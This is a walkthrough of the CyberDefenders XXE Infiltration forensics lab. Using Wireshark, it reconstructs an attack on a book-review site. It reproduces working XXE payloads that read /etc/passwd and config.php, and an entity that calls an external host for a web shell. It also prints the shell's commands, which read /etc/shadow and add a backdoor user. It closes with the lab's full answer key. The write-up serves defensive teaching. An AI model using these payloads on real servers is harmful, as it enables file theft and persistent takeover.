# XXE Infiltration Lab — CyberDefenders

> Analyzing a PCAP with Wireshark to identify an XXE vulnerability, extract the compromised credentials and detect the web shell uploaded for persistence.

| | |
|---|---|
| **Platform** | [CyberDefenders](https://cyberdefenders.org/) |
| **Lab** | XXE Infiltration |
| **Category** | Network Forensics / Incident Response |
| **Difficulty** | Easy |
| **Tools** | Wireshark |
| **File** | `XXEInfiltration.pcap` |

---

## Table of Contents

- [Scenario](#scenario)
- [Explained Simply](#explained-simply)
- [Summary](#summary)
- [Indicators of Compromise](#indicators-of-compromise-iocs)
- [Analysis](#analysis)
  - [Q1 — Highest open port](#q1--highest-open-port)
  - [Q2 — Vulnerable PHP script](#q2--vulnerable-php-script)
  - [Q3 — First malicious XML file](#q3--first-malicious-xml-file)
  - [Q4 — Configuration file read](#q4--configuration-file-read)
  - [Q5 — Database user password](#q5--database-user-password)
  - [Q6 — First MySQL login](#q6--first-mysql-login)
  - [Q7 — Web shell](#q7--web-shell)
- [Timeline](#timeline)
- [MITRE ATT&CK Mapping](#mitre-attck-mapping)
- [Mitigation](#mitigation)
- [Answers](#answers)

---

## Scenario

An automated alert flagged unusual XML data being processed by the server at `pageturner4books.net`, a book review platform. The goal is to reconstruct the attack chain from the network capture.

---

## Explained Simply

> This section is for readers with no background in IT or security. If you already know what XXE is, skip ahead to the [Summary](#summary).

### A few words you'll see

| Term | What it means, in plain words |
|---|---|
| **Server** | A computer that is always on and "serves" a website. When you open a site, you're talking to a server. |
| **Attacker** | The person trying to get into the server without permission. |
| **Port** | Think of the server as a building with many numbered doors. Each service (the website, the database…) answers at a different door. The website is usually door 80; the MySQL database is door 3306. |
| **Database** | The "archive" where the site stores its information: users, orders, reviews… |
| **Credentials** | Username + password. |
| **Configuration file** | A file where developers keep the site's settings — in this case, including the database password. |
| **PCAP** | A "recording" of all the network traffic that went through the server. It's what we analyze here, like reviewing security camera footage. |
| **Wireshark** | The program used to view and filter that recording. |

### The story: an online bookshop

`pageturner4books.net` is an online bookshop where people can send **book reviews**. Instead of typing the review into a text box, they upload an **XML file** with the review inside. The server receives the file, opens it and reads it.

### Step 1 — What is XML?

XML is just a way of writing organized data using tags, like this:

```xml
<review>
  <book>1984</book>
  <text>Loved it!</text>
</review>
```

Nothing dangerous here.

### Step 2 — What is the "parser"?

It's simply **the program that reads the XML file**. When you send a review, something on the server side has to open the file and understand what's in it. That "something" is a program called a parser (from *to parse*: to analyze, to read).

Think of it as **an employee who receives letters and reads them out loud**. They do exactly what the letter says, without asking whether it makes sense.

### Step 3 — What is an "entity"?

You know those automatic letters from the bank or the tax office?

> Hello **[NAME]**, your bill for **[MONTH]** is now available.

**[NAME]** and **[MONTH]** are blanks the computer fills in later with the right value. An entity in XML is exactly that: **a blank to be filled in**.

In XML it looks like this:

```xml
<!ENTITY name "Matilde">
<letter>Hello &name;</letter>
```

- The first line says: *"whenever you see `&name;`, replace it with Matilde"*.
- The second line uses that blank.

The employee (the parser) reads it and says: **"Hello Matilde"**.

Still harmless.

### Step 4 — The problem: what goes into the blank

XML doesn't force the blank to be filled with text written right there. It also lets you say **"fill it with the contents of a file"**:

```xml
<!ENTITY name SYSTEM "file:///drawer3/passwords.txt">
<letter>Hello &name;</letter>
```

This means: *"whenever you see `&name;`, go open the file `passwords.txt` **on your own computer** and paste whatever is in it here"*.

The employee obeys. They go to **their own** drawer, take out the paper and read it out loud: **"Hello webuser / Winter2024"**.

💡 **The key point:** the one who fetched the file was **the server, not the attacker**. The attacker never had access to the drawer — they just convinced the employee to open it for them.

### Step 5 — Why is it called XXE?

- **X**ML — the file type.
- e**X**ternal — the blank is filled with something **from outside** (a file), not text written in the letter.
- **E**ntity — the "blank to be filled in".

### Why did the attacker use XML?

Not by choice: **XML was the door that was left open.** The site accepted XML files and the parser had this dangerous feature switched on. Without it, the attacker had no way to read the server's internal files.

The file names — `TheGreatGatsby.xml`, `1984.xml`, `ToKillAMockingbird.xml`, `PrideandPrejudice.xml` — were **camouflage**: in a bookshop, files named after famous novels look like normal reviews and don't raise suspicion.

### What happened, step by step

1. **🔍 Knocking on doors.** The attacker tried every port on the server to see which were open. They found the website (port 80) and, worse, the **database open to the internet** (port 3306). No password yet, but they took note.
2. **🧪 First test.** They sent an XML "review" asking for a classic system file (`/etc/passwd`), just to check whether the trick worked.
3. **🗺️ Learning the layout.** They asked for the site's main file (`index.php`) to understand how the application was built.
4. **💰 The jackpot.** They asked for the configuration file (`config.php`). Inside, the developers had left the database username and password in plain text: **`webuser` / `Winter2024`**.
5. **🚪 Walking in the front door.** Five minutes later they used those credentials to log straight into the database — only possible because it was reachable from the internet.
6. **🎮 Installing a "remote control".** They managed to place a file called `booking.php` on the server. This is a **web shell**: a page that runs any command the attacker types into the URL. From here on they don't need the XML trick anymore — they control the server directly.
7. **👀 Looking around and stealing more.** Through the web shell they asked "who am I?" (`whoami`), "what system is this?" (`uname -a`), "what am I allowed to do?" (`sudo -l`), and read the file where the system stores users' passwords in scrambled form (`/etc/shadow`).
8. **🔑 Leaving a hidden key.** They created a new user on the server called `brown`. That way, even if someone found and deleted the web shell, they still had another way back in.

### What was the attacker's goal?

**To take control of the server and stay inside.**

XXE was only the crowbar to open the first lock. The real goal was to:
- get the **passwords**;
- get into the **database** (where customer data lives);
- secure **permanent access** (web shell + `brown` account).

From there they could steal data, use the server to attack other systems, or sell the access to someone else.

### The moral of the story

This attack wasn't caused by **one** flaw, but by **several in a chain**:

| Flaw | Why it mattered | How to fix it |
|---|---|---|
| The XML parser accepted external entities | Allowed reading internal files | Turn that feature off (a single setting) |
| Password written in a file inside the website | Reading the file was enough to get it | Keep passwords outside the website, somewhere protected |
| Database reachable from the internet | Allowed using the password directly | Only allow access from the server itself |
| The upload folder could run code | Allowed installing the web shell | Block code execution in that folder |

Fixing **any one** of these would have made the attack much harder. That's why security talks about **defense in depth**: several layers of protection, so a single mistake isn't enough to compromise everything.

---

## Summary

The attacker (`210.106.114.183`) port-scanned the server (`50.239.151.185`) and found, besides HTTP, MySQL exposed on port 3306. They then exploited an XXE vulnerability in the review upload endpoint (`/review/upload.php`), submitting XML files named after classic novels to blend in. This let them read local files, including `config.php`, from which they took the database credentials. Minutes later they authenticated directly to MySQL, planted a web shell (`booking.php`) and used it for reconnaissance and to create a backdoor user.

## Indicators of Compromise (IOCs)

| Type | Value | Notes |
|---|---|---|
| Attacker IP | `210.106.114.183` | Source of all malicious traffic |
| Victim IP | `50.239.151.185` | Apache server for `pageturner4books.net` |
| External server | `203.0.113.15` | Hosts the `booking.php` referenced in the OOB payload |
| Vulnerable endpoint | `/review/upload.php` | XML parser with external entities enabled |
| XML files | `TheGreatGatsby.xml`, `1984.xml`, `ToKillAMockingbird.xml`, `PrideandPrejudice.xml` | XXE payloads disguised as reviews |
| Web shell | `/uploads/booking.php` | Command execution via `?cmd=` |
| Credentials | `webuser` / `Winter2024` | Taken from `config.php` |
| Backdoor account | `brown` | Created with `useradd` |
| Exposed port | `3306/tcp` | MySQL reachable from the internet |

---

## Analysis

### Traffic overview

Before answering the questions, it helps to get a feel for the capture:

- **Statistics → Protocol Hierarchy**: most of the traffic is HTTP, with some MySQL, XML and `multipart/form-data` (uploads).
- **Statistics → Conversations → IPv4**: only two addresses — attacker and victim.
- **Statistics → Endpoints → TCP**: over 10,000 distinct TCP conversations, which on its own already points to a port scan.

<!-- ![Protocol Hierarchy](images/protocol-hierarchy.png) -->

### Q1 — Highest open port

> *Can you identify the highest-numbered port that is open on the victim's web server?*

The traffic pattern matches a **SYN scan** (half-open): the attacker sends a `SYN` to each port and never completes the handshake.

- Open port → the victim replies `SYN/ACK`
- Closed port → the victim replies `RST`

So we just isolate the `SYN/ACK` replies coming from the victim:

```
tcp.flags.syn == 1 && tcp.flags.ack == 1 && ip.src == 50.239.151.185
```

Adding `tcp.srcport` as a column (*right-click → Apply as Column*) and sorting shows the responding ports are **80 (HTTP)** and **3306 (MySQL)**.

<!-- ![SYN/ACK](images/q1-synack.png) -->

A quick alternative is `Statistics → Endpoints → TCP`, filtered by the victim's IP.

> Exposing MySQL to the internet is a serious misconfiguration — and it's exactly what lets the attacker use the credentials later on.

**Answer:** `3306`

---

### Q2 — Vulnerable PHP script

> *What's the complete URI of the PHP script vulnerable to XXE Injection?*

XXE payloads have to be sent to the server, so POST requests are the starting point:

```
http.request.method == "POST"
```

Several requests go to `/review/upload.php` carrying an XML file in `multipart/form-data`. Following the stream (*Follow → HTTP Stream*) shows the header `Host: pageturner4books.net` and, in one case, the contents of an internal server file reflected in the response — confirming the parser resolves external entities.

<!-- ![POST upload.php](images/q2-post.png) -->

**Answer:** `http://pageturner4books.net/review/upload.php`

---

### Q3 — First malicious XML file

> *What's the name of the first malicious XML file uploaded by the attacker?*

Sorting the POSTs to `/review/upload.php` by time, the first one has `filename="TheGreatGatsby.xml"` in its `Content-Disposition`, with the classic XXE payload to read `/etc/passwd`:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///etc/passwd" >
]>
<foo>&xxe;</foo>
```

<!-- ![TheGreatGatsby.xml](images/q3-gatsby.png) -->

#### How XXE works (technical)

XML allows **entities** to be declared in the `DOCTYPE`, acting as variables. An external entity (`SYSTEM`) can point to a URI — including `file://`. If the parser is configured to resolve external entities, when it reaches `&xxe;` it reads the referenced file and substitutes its contents. If the application returns that content in the response, the attacker can read arbitrary files from the server.

This first request got a `200 OK` with `Content-Length: 0` — nothing reflected — which explains why the attacker moved on to other files and techniques.

#### Upload progression

| File | Target | Purpose |
|---|---|---|
| `TheGreatGatsby.xml` | `file:///etc/passwd` | Initial test |
| `1984.xml` | `file:///var/www/html/index.php` | Map the application |
| `ToKillAMockingbird.xml` | `file:///var/www/html/config.php` | Credential theft |
| `PrideandPrejudice.xml` | `http://203.0.113.15/booking.php` | Parameter entities / `php://filter` payload |

Using well-known book titles as filenames is a simple form of **masquerading** on a review platform.

**Answer:** `TheGreatGatsby.xml`

---

### Q4 — Configuration file read

> *What's the name of the web app configuration file the attacker read?*

The `ToKillAMockingbird.xml` payload points to the application's configuration file:

```xml
<!ENTITY xxe SYSTEM "file:///var/www/html/config.php" >
```

This time the server's response contains the file's contents:

```php
<?php
$db_host = 'localhost';
$db_name = 'pageturner';
$db_user = 'webuser';
$db_pass = 'Winter2024';

$conn = new mysqli($db_host, $db_user, $db_pass, $db_name);
...
?>
```

<!-- ![config.php](images/q4-config.png) -->

**Answer:** `config.php`

---

### Q5 — Database user password

> *What is the password for the compromised database user?*

From the `config.php` obtained above:

| Field | Value |
|---|---|
| Database | `pageturner` |
| User | `webuser` |
| Password | `Winter2024` |

> ⚠️ Don't confuse `pageturner` (the database name) with the user — the user is `webuser`.

**Answer:** `Winter2024`

---

### Q6 — First MySQL login

> *What is the timestamp of the attacker's initial connection to the MySQL server using the compromised credentials after the exposure?*

To see MySQL authentication attempts:

```
mysql.login_request
```

There are login requests **before** the credential leak (around 11:47, during the scan, with an empty username). What matters is the first login **after** `config.php` was returned (packet 88338). The next request is packet **88348**, from source port `44984` to `3306`, with `user=webuser`.

To see absolute date/time: *View → Time Display Format → UTC Date and Time of Day*.

<!-- ![MySQL login](images/q6-mysql-login.png) -->

| Time (UTC) | Event |
|---|---|
| ~11:47 | MySQL connections without credentials (scan) |
| 12:03 | Response containing `config.php` |
| **12:08** | **First login as `webuser`** |

> MySQL uses a binary protocol, so *Follow TCP Stream* shows hard-to-read data — Wireshark's dissector (`mysql.*`) is the practical way in.

**Answer:** `2024-05-31 12:08`

---

### Q7 — Web shell

> *Can you identify the name of the web shell that the attacker uploaded for remote code execution and persistence?*

The last upload, `PrideandPrejudice.xml`, uses a different technique — parameter entities and the `php://filter` wrapper:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY >
  <!ENTITY % payload SYSTEM "http://203.0.113.15/booking.php">
  <!ENTITY % internals "<!ENTITY file SYSTEM
    'php://filter/read=convert.base64-encode/resource=%payload;'>">
]>
<foo>&file;</foo>
```

- `%payload` is a **parameter entity** (usable only inside the DTD) pointing to a remote resource on the attacker's server.
- `php://filter/read=convert.base64-encode/resource=...` is a PHP wrapper that reads a resource and returns it Base64-encoded — handy for carrying content (PHP, binary, special characters) without breaking the XML.

> 📝 Note: as it appears in the capture, the payload isn't technically correct — the `%internals` entity is declared but never invoked (`%internals;`), so `&file;` would not be defined by a strict parser. What matters for the investigation is the referenced resource.

Confirmation comes later in the HTTP traffic. Filtering requests to the uploads folder:

```
http.request.uri contains "booking.php"
```

shows a sequence of GETs to `/uploads/booking.php` with a `cmd` parameter — the classic signature of a web shell:

```
GET /uploads/booking.php?cmd=whoami
GET /uploads/booking.php?cmd=uname%20-a
GET /uploads/booking.php?cmd=sudo%20-l
GET /uploads/booking.php?cmd=cat%20/etc/shadow
GET /uploads/booking.php?cmd=cat%20/etc/passwd
GET /uploads/booking.php?cmd=useradd%20-m%20-s%20/bin/bash%20brown
```

<!-- ![Web shell](images/q7-webshell.png) -->

| Command | Purpose | ATT&CK |
|---|---|---|
| `whoami` | Current user context | T1033 |
| `uname -a` | OS/kernel info | T1082 |
| `sudo -l` | Possible privilege escalation paths | T1069 |
| `cat /etc/shadow` | Password hashes | T1003.008 |
| `cat /etc/passwd` | Enumerate accounts | T1087.001 |
| `useradd -m -s /bin/bash brown` | Backdoor account | T1136.001 |

The name `booking.php` was chosen to look legitimate on a book platform.

**Answer:** `booking.php`

---

## Timeline

All times in UTC, on 2024-05-31.

| Time | Phase | Activity |
|---|---|---|
| 11:47 | Reconnaissance | Port scan begins; MySQL probed without credentials |
| 11:55 | Initial access | `TheGreatGatsby.xml` → `/etc/passwd` |
| 11:57 | Initial access | `1984.xml` → `index.php` |
| 12:00 | Initial access | `ToKillAMockingbird.xml` → `config.php` |
| 12:03 | Credential access | `config.php` contents returned |
| 12:08 | Valid accounts | First MySQL login as `webuser` |
| 12:15 | Initial access | `PrideandPrejudice.xml` (references `booking.php`) |
| 12:16 | Valid accounts | Second MySQL login |
| 12:19 | Execution | Web shell active — `?cmd=whoami` |
| 12:21 | Discovery | `uname -a`, `sudo -l`, `/etc/shadow` |
| 12:29 | Persistence | User `brown` created |

## MITRE ATT&CK Mapping

| Tactic | Technique | ID |
|---|---|---|
| Reconnaissance / Discovery | Network Service Discovery | T1046 |
| Initial Access | Exploit Public-Facing Application | T1190 |
| Defense Evasion | Masquerading | T1036 |
| Credential Access | Unsecured Credentials: Credentials In Files | T1552.001 |
| Initial Access / Persistence | Valid Accounts | T1078 |
| Persistence | Server Software Component: Web Shell | T1505.003 |
| Execution | Command and Scripting Interpreter: Unix Shell | T1059.004 |
| Discovery | System Owner/User Discovery | T1033 |
| Discovery | System Information Discovery | T1082 |
| Discovery | Permission Groups Discovery | T1069 |
| Discovery | Account Discovery: Local Account | T1087.001 |
| Credential Access | OS Credential Dumping: /etc/passwd and /etc/shadow | T1003.008 |
| Persistence | Create Account: Local Account | T1136.001 |

## Mitigation

**Immediate**
- Isolate the server and preserve evidence (disk image, memory, Apache and MySQL logs).
- Remove `/uploads/booking.php` and the `brown` account; review `/etc/passwd`, `/etc/shadow`, `sudoers`, crontabs and SSH keys.
- Rotate the `webuser` password and all system credentials, since `/etc/shadow` was read.

**Root cause**
- **Disable external entities and DTDs in the XML parser.** In PHP 8+ with libxml ≥ 2.9, external entity loading is disabled by default — the problem appears when `LIBXML_NOENT` or `LIBXML_DTDLOAD` is passed. Older versions used `libxml_disable_entity_loader(true)` (now deprecated).
- **Close port 3306** to the internet; MySQL should listen only on `localhost` or an internal network.
- **Block code execution in the uploads folder** (e.g. `php_admin_flag engine off` for `/uploads/`) and validate file type and content.
- Move credentials out of files inside the webroot (environment variables or a secrets manager) and use a least-privilege database user.

**Detection**
- WAF/IDS rules for `<!DOCTYPE`, `<!ENTITY ... SYSTEM`, `file://` and `php://filter` in request bodies.
- Egress filtering on web servers and alerts for unexpected outbound connections (e.g. to `203.0.113.15`).
- Alerts for requests to `.php` files in upload directories and for parameters like `cmd=`.

## Answers

| # | Question | Answer |
|---|---|---|
| Q1 | Highest open port | `3306` |
| Q2 | Vulnerable script URI | `http://pageturner4books.net/review/upload.php` |
| Q3 | First malicious XML | `TheGreatGatsby.xml` |
| Q4 | Configuration file read | `config.php` |
| Q5 | Database user password | `Winter2024` |
| Q6 | First MySQL login | `2024-05-31 12:08` |
| Q7 | Web shell | `booking.php` |

---

*Write-up produced for educational purposes as part of the CyberDefenders XXE Infiltration lab.*